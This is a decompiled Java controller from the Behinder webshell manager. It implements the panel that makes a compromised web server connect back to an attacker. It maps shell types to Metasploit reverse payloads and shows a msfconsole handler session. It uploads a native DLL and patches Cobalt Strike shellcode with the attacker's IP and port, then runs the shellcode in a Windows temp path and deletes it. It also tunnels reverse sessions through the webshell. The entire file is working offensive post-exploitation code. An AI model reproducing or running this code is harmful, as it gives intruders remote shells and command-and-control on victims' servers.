/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.ui.controller;

import java.io.ByteArrayInputStream;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javafx.application.Platform;
import javafx.beans.value.ChangeListener;
import javafx.beans.value.ObservableValue;
import javafx.fxml.FXML;
import javafx.scene.control.Button;
import javafx.scene.control.CheckBox;
import javafx.scene.control.Label;
import javafx.scene.control.RadioButton;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.control.Toggle;
import javafx.scene.control.ToggleGroup;
import javafx.scene.image.Image;
import javafx.scene.image.ImageView;
import net.rebeyond.behinder.core.IShellService;
import net.rebeyond.behinder.dao.ShellManager;
import net.rebeyond.behinder.utils.Utils;
import org.json.JSONArray;
import org.json.JSONObject;

public class ReverseViewController {
    private ShellManager shellManager;
    @FXML
    private TextField reverseIPText;
    @FXML
    private TextField reversePortText;
    @FXML
    private RadioButton reverseTypeMeterRadio;
    @FXML
    private RadioButton reverseTypeShellRadio;
    @FXML
    private RadioButton reverseTypeColbatRadio;
    @FXML
    private Button reverseButton;
    @FXML
    private TextArea reverseHelpTextArea;
    @FXML
    private CheckBox isolatedCheckBox;
    private IShellService currentShellService;
    private JSONObject shellEntity;
    private JSONObject effectShellEntity;
    private List<Thread> reversePortMapThreadList = new ArrayList<Thread>();
    private List<Thread> workList;
    Map<String, String> basicInfoMap;
    private Label statusLabel;
    private List<ReversePortMapWorker> ReversePortMapWorkerList = new ArrayList<ReversePortMapWorker>();
    private String helpContentTemplate = "root@silver:/tmp# msfconsole\r\nmsf > use exploit/multi/handler \r\nmsf exploit(multi/handler) > set payload %s\r\npayload => %s\r\nmsf exploit(multi/handler) > show options\r\n\r\nPayload options (%s):\r\n\r\n   Name   Current Setting  Required  Description\r\n   ----   ---------------  --------  -----------\r\n   LHOST                   yes       The listen address (an interface may be specified)\r\n   LPORT  4444             yes       The listen port\r\n\r\n\r\nExploit target:\r\n\r\n   Id  Name\r\n   --  ----\r\n   0   Wildcard Target\r\n\r\n\r\nmsf exploit(multi/handler) > set lhost 0.0.0.0\r\nlhost => 0.0.0.0\r\nmsf exploit(multi/handler) > exploit \r\n\r\n[*] Started reverse TCP handler on 0.0.0.0:4444 \r\n[*] Sending stage (53859 bytes) to 119.3.72.174\r\n[*] Meterpreter session 1 opened (192.168.0.166:4444 -> 119.3.72.174:47157) at 2018-08-23 11:03:41 +0800\r\n\r\nmeterpreter > ";
    private Map<String, Map<String, String>> payloadList;

    public void init(IShellService shellService, List<Thread> workList, Label statusLabel, Map<String, String> basicInfoMap) {
        this.currentShellService = shellService;
        this.shellEntity = shellService.getShellEntity();
        this.effectShellEntity = shellService.getEffectShellEntity();
        this.workList = workList;
        this.basicInfoMap = basicInfoMap;
        this.statusLabel = statusLabel;
        this.initReverseView();
    }

    private void initPayloadList() {
        HashMap<String, Map<String, String>> payloadList = new HashMap<String, Map<String, String>>();
        HashMap<String, String> meterPayloadList = new HashMap<String, String>();
        meterPayloadList.put("jsp", "java/meterpreter/reverse_tcp");
        meterPayloadList.put("php", "php/meterpreter/reverse_tcp");
        meterPayloadList.put("aspx", "windows/meterpreter/reverse_tcp");
        payloadList.put("meter", meterPayloadList);
        HashMap<String, String> shellPayloadList = new HashMap<String, String>();
        shellPayloadList.put("jsp", "java/jsp_shell_reverse_tcp");
        shellPayloadList.put("php", "php/reverse_php");
        shellPayloadList.put("aspx", "windows/shell/reverse_tcp");
        payloadList.put("shell", shellPayloadList);
        payloadList.put("cs", meterPayloadList);
        this.payloadList = payloadList;
    }

    private void initReverseView() {
        this.initPayloadList();
        this.initHelpContent();
        ToggleGroup radioGroup = new ToggleGroup();
        this.reverseTypeMeterRadio.setToggleGroup(radioGroup);
        this.reverseTypeShellRadio.setToggleGroup(radioGroup);
        this.reverseTypeColbatRadio.setToggleGroup(radioGroup);
        this.reverseTypeMeterRadio.setUserData("meter");
        this.reverseTypeShellRadio.setUserData("shell");
        this.reverseTypeColbatRadio.setUserData("cs");
        radioGroup.selectedToggleProperty().addListener(new ChangeListener<Toggle>(){

            @Override
            public void changed(ObservableValue<? extends Toggle> observable2, Toggle oldValue, Toggle newValue) {
                String reverseType = newValue.getUserData().toString();
                ReverseViewController.this.updateHelpContent(reverseType);
            }
        });
        radioGroup.selectToggle(this.reverseTypeShellRadio);
        try {
            ImageView icon = new ImageView();
            icon.setImage(new Image(new ByteArrayInputStream(Utils.getResourceData("net/rebeyond/behinder/resource/reverse.png"))));
            icon.setFitHeight(14.0);
            icon.setPreserveRatio(true);
            this.reverseButton.setGraphic(icon);
        } catch (Exception exception) {
            // empty catch block
        }
        this.reverseButton.setOnAction(event -> {
            String targetIP = this.reverseIPText.getText();
            String targetPort = this.reversePortText.getText();
            if (!Utils.checkIP(targetIP) || !Utils.checkPort(targetPort)) {
                Utils.showErrorMessage("\u63d0\u793a", "IP\u6216\u7aef\u53e3\u683c\u5f0f\u9519\u8bef\uff0c\u8bf7\u67e5\u8bc1\u540e\u518d\u8bd5");
                return;
            }
            if (this.reverseButton.getText().equals("\u5173\u95ed")) {
                this.reverseButton.setText("\u7ed9\u6211\u8fde");
                for (ReversePortMapWorker reversePortMapWorker : this.ReversePortMapWorkerList) {
                    try {
                        reversePortMapWorker.stop();
                    } catch (Exception exception) {}
                }
                this.ReversePortMapWorkerList.clear();
                Runnable runner = () -> {
                    try {
                        JSONObject result = this.currentShellService.stopReversePortMap(targetPort);
                        System.out.println("stopReversePortMap:" + result);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                };
                Thread worker = new Thread(runner);
                this.workList.add(worker);
                worker.start();
                return;
            }
            Runnable runner = () -> {
                boolean isPortMapTunnel = false;
                try {
                    String actualTargetIP = targetIP;
                    RadioButton currentTypeRadio = (RadioButton)radioGroup.getSelectedToggle();
                    if (currentTypeRadio == null) {
                        Platform.runLater(() -> this.statusLabel.setText("\u8bf7\u5148\u9009\u62e9\u53cd\u5f39\u7c7b\u578b\u3002"));
                        return;
                    }
                    if (targetIP.equals("127.0.0.1") || targetIP.equals("localhost")) {
                        this.startReversePortMap("127.0.0.1", targetPort);
                        isPortMapTunnel = true;
                    } else if (this.isolatedCheckBox.isSelected()) {
                        System.out.println("yes...");
                        this.startReversePortMap(targetIP, targetPort);
                        isPortMapTunnel = true;
                        actualTargetIP = "127.0.0.1";
                    }
                    boolean finalIsPortMapTunnel1 = isPortMapTunnel;
                    Platform.runLater(() -> {
                        if (finalIsPortMapTunnel1) {
                            this.reverseButton.setText("\u5173\u95ed");
                        }
                    });
                    String type = currentTypeRadio.getUserData().toString();
                    JSONObject resultObj = null;
                    if (type.equals("cs")) {
                        String osInfo = this.basicInfoMap.get("osInfo");
                        if (!Utils.isWindows(this.basicInfoMap)) {
                            Platform.runLater(() -> Utils.showErrorMessage("\u63d0\u793a", "cs\u4e0a\u7ebf\u6682\u4e0d\u652f\u6301\u975ewindows\u5e73\u53f0\u670d\u52a1\u7aef"));
                            return;
                        }
                        if (this.effectShellEntity.getString("type").equals("php")) {
                            Platform.runLater(() -> Utils.showErrorMessage("\u63d0\u793a", "cs\u4e0a\u7ebf\u6682\u4e0d\u652f\u6301php\u670d\u52a1\u7aef"));
                            return;
                        }
                        String remoteUploadPath = "c:/windows/temp/" + Utils.getRandomString(new Random().nextInt(10)) + ".log";
                        if (this.effectShellEntity.getString("type").equals("jsp")) {
                            if (this.basicInfoMap.get("arch").toString().indexOf("64") >= 0) {
                                int portByteIndex = 274;
                                byte[] nativeLibraryFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/native/JavaNative_x64.dll");
                                byte[] payloadFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/shellcode/cs.payload.64");
                                int num = Integer.parseInt(targetPort);
                                payloadFileContent[portByteIndex] = (byte)(num & 0xFF);
                                payloadFileContent[portByteIndex + 1] = (byte)((num & 0xFF00) >> 8);
                                payloadFileContent = Utils.mergeBytes(payloadFileContent, actualTargetIP.getBytes());
                                payloadFileContent = Utils.mergeBytes(payloadFileContent, new byte[]{0, 0, 0, 0, 0});
                                this.currentShellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                                resultObj = this.currentShellService.executePayload(remoteUploadPath, Base64.getEncoder().encodeToString(payloadFileContent));
                                this.currentShellService.deleteFile(remoteUploadPath);
                            } else {
                                int portByteIndex = 196;
                                byte[] nativeLibraryFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/native/JavaNative_x32.dll");
                                byte[] payloadFileContent = Utils.getResourceData("net/rebeyond/behinder/resource/shellcode/cs.payload.32");
                                int num = Integer.parseInt(targetPort);
                                payloadFileContent[portByteIndex] = (byte)(num & 0xFF);
                                payloadFileContent[portByteIndex + 1] = (byte)((num & 0xFF00) >> 8);
                                payloadFileContent = Utils.mergeBytes(payloadFileContent, actualTargetIP.getBytes());
                                payloadFileContent = Utils.mergeBytes(payloadFileContent, new byte[]{0, 0, 0, 0, 0});
                                this.currentShellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                                resultObj = this.currentShellService.executePayload(remoteUploadPath, Base64.getEncoder().encodeToString(payloadFileContent));
                                this.currentShellService.deleteFile(remoteUploadPath);
                            }
                        } else if (this.effectShellEntity.getString("type").equals("aspx")) {
                            resultObj = this.currentShellService.connectBack(type, actualTargetIP, targetPort);
                            String status = resultObj.getString("status");
                            if (status.equals("fail")) {
                                JSONObject finalResultObj = resultObj;
                                Platform.runLater(() -> {
                                    String msg = finalResultObj.getString("msg");
                                    this.statusLabel.setText("\u53cd\u5f39\u5931\u8d25:" + msg);
                                });
                            } else {
                                Platform.runLater(() -> this.statusLabel.setText("\u53cd\u5f39\u6210\u529f\u3002"));
                            }
                        }
                    } else {
                        Thread.sleep(2000L);
                        resultObj = this.currentShellService.connectBack(type, actualTargetIP, targetPort);
                    }
                    String status = resultObj.getString("status");
                    if (status.equals("fail")) {
                        JSONObject finalResultObj = resultObj;
                        Platform.runLater(() -> {
                            String msg = finalResultObj.getString("msg");
                            this.statusLabel.setText("\u53cd\u5f39\u5931\u8d25:" + msg);
                        });
                    } else {
                        Platform.runLater(() -> this.statusLabel.setText("\u53cd\u5f39\u6210\u529f\u3002"));
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                    Platform.runLater(() -> this.statusLabel.setText("\u64cd\u4f5c\u5931\u8d25:" + e.getMessage()));
                }
            };
            Thread worker = new Thread(runner);
            this.workList.add(worker);
            worker.start();
        });
    }

    private void initHelpContent() {
        this.reverseHelpTextArea.setText("root@silver:/tmp# msfconsole\r\nmsf > use exploit/multi/handler \r\nmsf exploit(multi/handler) > set payload %s\r\npayload => %s\r\nmsf exploit(multi/handler) > show options\r\n\r\nPayload options (%s):\r\n\r\n   Name   Current Setting  Required  Description\r\n   ----   ---------------  --------  -----------\r\n   LHOST                   yes       The listen address (an interface may be specified)\r\n   LPORT  4444             yes       The listen port\r\n\r\n\r\nExploit target:\r\n\r\n   Id  Name\r\n   --  ----\r\n   0   Wildcard Target\r\n\r\n\r\nmsf exploit(multi/handler) > set lhost 0.0.0.0\r\nlhost => 0.0.0.0\r\nmsf exploit(multi/handler) > exploit \r\n\r\n[*] Started reverse TCP handler on 0.0.0.0:4444 \r\n[*] Sending stage (53859 bytes) to 119.3.72.174\r\n[*] Meterpreter session 1 opened (192.168.0.166:4444 -> 119.3.72.174:47157) at 2018-08-23 11:03:41 +0800\r\n\r\nmeterpreter > ");
    }

    private void updateHelpContent(String reverseType) {
        String helpContent = "";
        if (reverseType.equals("cs")) {
            helpContent = "\u51b0\u874e\u652f\u6301Java\u548cAspx\u7248\u672c\u7684CobaltStrike\u4e00\u952e\u4e0a\u7ebf\u529f\u80fd\uff0c\u91c7\u7528windows/beacon_https/reverse_https\u4e0a\u7ebf\u65b9\u5f0f\u3002\r\n\u56e0\u4e3a\u51b0\u874e\u91c7\u7528\u6ce8\u5165JVM\u8fdb\u7a0b\u65b9\u5f0f\u6765\u690d\u5165\u4ee3\u7801\uff0c\u5982\u679c\u9700\u8981\u9000\u51facs\u4f1a\u8bdd\uff0c\u9700\u5148\u5c06cs\u4f1a\u8bdd\u8fc1\u79fb\u81f3\u5176\u4ed6\u8fdb\u7a0b\u518d\u9000\u51fa\uff0c\u907f\u514dJVM\u8fdb\u7a0b\u505c\u6b62\u3002";
            this.reverseHelpTextArea.setText(helpContent);
        } else {
            String shellType = this.effectShellEntity.getString("type");
            String payloadName = this.payloadList.get(reverseType).get(shellType);
            helpContent = String.format(this.helpContentTemplate, payloadName, payloadName, payloadName);
        }
        this.reverseHelpTextArea.setText(helpContent);
    }

    private void startReversePortMap(String listenIP, String listenPort) {
        Runnable worker = () -> {
            try {
                JSONObject result = new JSONObject();
                if (this.effectShellEntity.get("type").equals("php")) {
                    result.put("status", "success");
                    Runnable backgroudRunner = () -> {
                        try {
                            JSONObject test = this.currentShellService.createReversePortMap(listenPort);
                            System.out.println("test:" + test);
                        } catch (Exception exception) {
                            // empty catch block
                        }
                    };
                    new Thread(backgroudRunner).start();
                    Thread.sleep(2000L);
                } else {
                    result = this.currentShellService.createReversePortMap(listenPort);
                }
                if (result.get("status").equals("success")) {
                    result = this.currentShellService.listReversePortMap();
                    HashMap<String, Object> paramMap = new HashMap<String, Object>();
                    paramMap.put("listenIP", listenIP);
                    paramMap.put("listenPort", listenPort);
                    System.out.println("paramMap:" + paramMap);
                    ReversePortMapWorker reversePortMapWorkerDaemon = new ReversePortMapWorker("daemon", paramMap);
                    this.ReversePortMapWorkerList.add(reversePortMapWorkerDaemon);
                    Thread reversePortMapWorker = new Thread(reversePortMapWorkerDaemon);
                    reversePortMapWorker.start();
                    this.reversePortMapThreadList.add(reversePortMapWorker);
                    this.workList.add(reversePortMapWorker);
                    Platform.runLater(() -> this.statusLabel.setText("\u901a\u4fe1\u96a7\u9053\u521b\u5efa\u6210\u529f\u3002"));
                } else {
                    String msg = result.getString("msg");
                    Platform.runLater(() -> this.statusLabel.setText("\u901a\u4fe1\u96a7\u9053\u521b\u5efa\u5931\u8d25\uff1a" + msg));
                }
            } catch (Exception e) {
                Platform.runLater(() -> this.statusLabel.setText("\u901a\u4fe1\u96a7\u9053\u521b\u5efa\u5931\u8d25\uff1a" + e.getMessage()));
            }
        };
        Thread woker = new Thread(worker);
        woker.start();
        this.workList.add(woker);
    }

    static /* synthetic */ void access$000(ReverseViewController x0, String x1) {
        x0.updateHelpContent(x1);
    }

    static /* synthetic */ List access$100(ReverseViewController x0) {
        return x0.reversePortMapThreadList;
    }

    static /* synthetic */ IShellService access$200(ReverseViewController x0) {
        return x0.currentShellService;
    }

    static /* synthetic */ List access$300(ReverseViewController x0) {
        return x0.ReversePortMapWorkerList;
    }

    static /* synthetic */ List access$400(ReverseViewController x0) {
        return x0.workList;
    }

    class ReversePortMapWorker
    implements Runnable {
        private String threadType;
        private Map<String, Object> paramMap;
        private Map<String, Map<String, Object>> socketMetaList = new HashMap<String, Map<String, Object>>();

        public ReversePortMapWorker(String threadType, Map<String, Object> paramMap) {
            this.threadType = threadType;
            this.paramMap = paramMap;
        }

        public void stop() {
            for (String key : this.socketMetaList.keySet()) {
                Socket socket = (Socket)this.socketMetaList.get(key).get("socket");
                try {
                    socket.close();
                } catch (Exception exception) {}
            }
            this.socketMetaList = null;
            for (Thread thread2 : ReverseViewController.this.reversePortMapThreadList) {
                thread2.stop();
            }
        }

        @Override
        public void run() {
            if (this.threadType.equals("daemon")) {
                String listenIP = this.paramMap.get("listenIP").toString();
                int listenPort = Integer.parseInt(this.paramMap.get("listenPort").toString());
                try {
                    JSONObject result;
                    JSONArray socketArr;
                    while ((socketArr = new JSONArray((result = ReverseViewController.this.currentShellService.listReversePortMap()).getString("msg"))).length() != 0) {
                        for (int i = 0; i < socketArr.length(); ++i) {
                            JSONObject socketObj = socketArr.getJSONObject(i);
                            String socketHash = socketObj.getString("socketHash");
                            if (!socketHash.startsWith("reverseportmap_socket") || this.socketMetaList.containsKey(socketHash)) continue;
                            HashMap<String, Object> socketMeta = new HashMap<String, Object>();
                            socketMeta.put("status", "ready");
                            Socket socket = new Socket(listenIP, listenPort);
                            socketMeta.put("status", "connected");
                            socketMeta.put("socket", socket);
                            socketMeta.put("socketHash", socketHash);
                            this.socketMetaList.put(socketHash, socketMeta);
                            HashMap<String, Object> paramMap = new HashMap<String, Object>();
                            paramMap.put("listenIP", listenIP);
                            paramMap.put("listenPort", listenPort);
                            paramMap.put("socketMeta", socketMeta);
                            ReversePortMapWorker reversePortMapWorkerReader = new ReversePortMapWorker("read", paramMap);
                            ReversePortMapWorker reversePortMapWorkerWriter = new ReversePortMapWorker("write", paramMap);
                            ReverseViewController.this.ReversePortMapWorkerList.add(reversePortMapWorkerReader);
                            ReverseViewController.this.ReversePortMapWorkerList.add(reversePortMapWorkerWriter);
                            Thread reader = new Thread(reversePortMapWorkerReader);
                            Thread writer = new Thread(reversePortMapWorkerWriter);
                            ReverseViewController.this.reversePortMapThreadList.add(reader);
                            ReverseViewController.this.reversePortMapThreadList.add(writer);
                            ReverseViewController.this.workList.add(reader);
                            ReverseViewController.this.workList.add(writer);
                            reader.start();
                            writer.start();
                        }
                        Thread.sleep(3000L);
                    }
                } catch (Exception e) {}
            } else if (this.threadType.equals("read")) {
                Map socketMeta = (Map)this.paramMap.get("socketMeta");
                String socketHash = socketMeta.get("socketHash").toString();
                Socket socket = (Socket)socketMeta.get("socket");
                try {
                    Object msg;
                    JSONObject responseObj;
                    while ((responseObj = ReverseViewController.this.currentShellService.readReversePortMapData(socketHash)).getString("status").equals("success")) {
                        msg = responseObj.getString("msg");
                        byte[] data = Base64.getDecoder().decode((String)msg);
                        socket.getOutputStream().write(data);
                        socket.getOutputStream().flush();
                    }
                    try {
                        msg = ReverseViewController.this.currentShellService.closeReversePortMap(socketHash);
                    } catch (Exception exception) {
                        exception.printStackTrace();
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                    try {
                        JSONObject exception = ReverseViewController.this.currentShellService.stopReversePortMap(this.paramMap.get("listenPort").toString());
                    } catch (Exception exception) {
                        exception.printStackTrace();
                    }
                }
            } else if (this.threadType.equals("write")) {
                Map socketMeta = (Map)this.paramMap.get("socketMeta");
                String socketHash = socketMeta.get("socketHash").toString();
                Socket socket = (Socket)socketMeta.get("socket");
                while (true) {
                    try {
                        byte[] buf = new byte[20480];
                        int bytesRead = socket.getInputStream().read(buf);
                        while (bytesRead > 0) {
                            ReverseViewController.this.currentShellService.writeReversePortMapData(Arrays.copyOfRange(buf, 0, bytesRead), socketHash);
                            bytesRead = socket.getInputStream().read(buf);
                        }
                    } catch (SocketTimeoutException e) {
                        continue;
                    } catch (Exception e) {
                        try {
                            JSONObject jSONObject = ReverseViewController.this.currentShellService.stopReversePortMap(this.paramMap.get("listenPort").toString());
                        } catch (Exception exception) {}
                    }
                    break;
                }
            }
        }

        public void close(String listenIP, String listenPort) {
        }
    }
}

